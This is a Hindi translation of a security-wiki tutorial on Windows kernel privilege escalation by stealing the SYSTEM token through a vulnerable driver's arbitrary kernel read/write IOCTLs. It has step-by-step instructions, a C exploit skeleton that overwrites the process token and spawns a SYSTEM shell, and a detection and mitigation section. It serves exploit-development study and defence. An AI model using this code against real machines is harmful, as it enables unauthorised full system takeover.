# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows कर्नेल EoP: मनमाना कर्नेल R/W इस्तेमाल करके टोकन चुराना

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

यदि कोई असुरक्षित ड्राइवर ऐसा IOCTL उपलब्ध कराता है जो हमलावर को मनमाने ढंग से कर्नेल पढ़ने और/या लिखने की क्षमता देता है, तो SYSTEM एक्सेस टोकन चुराकर NT AUTHORITY\SYSTEM तक विशेषाधिकार बढ़ाना अक्सर संभव होता है। यह तकनीक SYSTEM प्रक्रिया के EPROCESS से Token पॉइंटर को कॉपी करके वर्तमान प्रक्रिया के EPROCESS में रखती है।<sup>[[2]](#references)</sup>

यह क्यों काम करता है:
- हर प्रक्रिया में एक EPROCESS संरचना होती है, जिसमें (अन्य फ़ील्ड के अलावा) Token होता है (वास्तव में, यह टोकन ऑब्जेक्ट का EX_FAST_REF है)।
- SYSTEM प्रक्रिया (PID 4) के पास ऐसा टोकन होता है जिसमें सभी विशेषाधिकार सक्षम होते हैं।
- वर्तमान प्रक्रिया के EPROCESS.Token को SYSTEM टोकन पॉइंटर से बदलने पर वर्तमान प्रक्रिया तुरंत SYSTEM के रूप में चलने लगती है।<sup>[[1]](#references)</sup>

> EPROCESS में ऑफ़सेट Windows के विभिन्न संस्करणों में अलग-अलग होते हैं। उन्हें गतिशील रूप से (सिंबल के ज़रिए) निर्धारित करें या संस्करण-विशिष्ट कॉन्स्टेंट इस्तेमाल करें। यह भी याद रखें कि EPROCESS.Token एक EX_FAST_REF है (निचले 3 बिट रेफ़रेंस-काउंट फ़्लैग होते हैं)।

## <span class="translation-source-anchor" id="high-level-steps"></span>उच्च-स्तरीय चरण

1) ntoskrnl.exe का बेस ढूँढ़ें और PsInitialSystemProcess का पता निर्धारित करें।
   - यूज़र मोड से, लोड किए गए ड्राइवरों के बेस पाने के लिए NtQuerySystemInformation(SystemModuleInformation) या EnumDeviceDrivers इस्तेमाल करें।
   - उसका पता पाने के लिए PsInitialSystemProcess का ऑफ़सेट (सिंबल/रिवर्स इंजीनियरिंग से) कर्नेल बेस में जोड़ें।
2) PsInitialSystemProcess पर मौजूद पॉइंटर पढ़ें → यह SYSTEM के EPROCESS का कर्नेल पॉइंटर है।
3) SYSTEM EPROCESS से UniqueProcessId और ActiveProcessLinks के ऑफ़सेट पढ़ें, फिर EPROCESS संरचनाओं की द्वि-दिशात्मक लिंक्ड सूची (ActiveProcessLinks.Flink/Blink) में तब तक आगे बढ़ें, जब तक ऐसा EPROCESS न मिल जाए जिसका UniqueProcessId, GetCurrentProcessId() के बराबर हो। ये दोनों रखें:
   - EPROCESS_SYSTEM (SYSTEM के लिए)
   - EPROCESS_SELF (वर्तमान प्रक्रिया के लिए)
4) SYSTEM टोकन का मान पढ़ें: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset)।
   - निचले 3 बिट हटाएँ: Token_SYS_masked = Token_SYS & ~0xF (आमतौर पर ~0xF या ~0x7, बिल्ड के अनुसार; x64 पर निचले 3 बिट इस्तेमाल होते हैं — 0xFFFFFFFFFFFFFFF8 मास्क)।
5) विकल्प A (आम): एम्बेडेड रेफ़रेंस काउंट को सुसंगत रखने के लिए अपने वर्तमान टोकन के निचले 3 बिट सुरक्षित रखें और उन्हें SYSTEM के पॉइंटर के साथ जोड़ें।
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) अपने कर्नेल राइट प्रिमिटिव का इस्तेमाल करके Token_NEW को वापस (EPROCESS_SELF + TokenOffset) में लिखें।
7) अब आपकी वर्तमान प्रक्रिया SYSTEM है। पुष्टि करने के लिए वैकल्पिक रूप से नया cmd.exe या powershell.exe शुरू करें।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>छद्म कोड

नीचे एक ढाँचा दिया गया है, जो किसी असुरक्षित ड्राइवर के केवल दो IOCTL का इस्तेमाल करता है—एक 8-बाइट कर्नेल रीड के लिए और दूसरा 8-बाइट कर्नेल राइट के लिए। इसे अपने ड्राइवर के इंटरफ़ेस से बदलें।<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- ऑफ़सेट: सही ऑफ़सेट पाने के लिए लक्ष्य के PDB के साथ WinDbg का `dt nt!_EPROCESS` इस्तेमाल करें, या रनटाइम सिंबल लोडर का उपयोग करें। बिना जाँचे-परखे ऑफ़सेट हार्डकोड न करें।
- मास्क: x64 पर टोकन एक EX_FAST_REF होता है; निचले 3 बिट रेफ़रेंस काउंट बिट होते हैं। अपने टोकन के मूल निचले बिट बनाए रखने से रेफ़रेंस काउंट में तत्काल विसंगतियों से बचा जा सकता है।
- स्थिरता: मौजूदा प्रक्रिया को उन्नत करना बेहतर है; यदि आप थोड़े समय के लिए चलने वाले हेल्पर को उन्नत करते हैं, तो उसके बंद होने पर SYSTEM पहुँच खो सकती है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>पहचान और शमन
- शक्तिशाली IOCTL उपलब्ध कराने वाले अहस्ताक्षरित या अविश्वसनीय तृतीय-पक्ष ड्राइवर लोड करना ही इसका मूल कारण है।
- कर्नेल ड्राइवर ब्लॉकलिस्ट (HVCI/CI), DeviceGuard और अटैक सरफ़ेस रिडक्शन नियम असुरक्षित ड्राइवरों को लोड होने से रोक सकते हैं।
- EDR मनमाने ढंग से रीड/राइट करने वाले संदिग्ध IOCTL क्रम और टोकन स्वैप पर नज़र रख सकता है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [HTB Reaper: फ़ॉर्मैट-स्ट्रिंग लीक + स्टैक BOF → VirtualAlloc ROP (RCE) और कर्नेल टोकन चोरी](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows कर्नेल एक्सप्लॉइट डेवलपमेंट (टोकन चोरी के उदाहरण)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
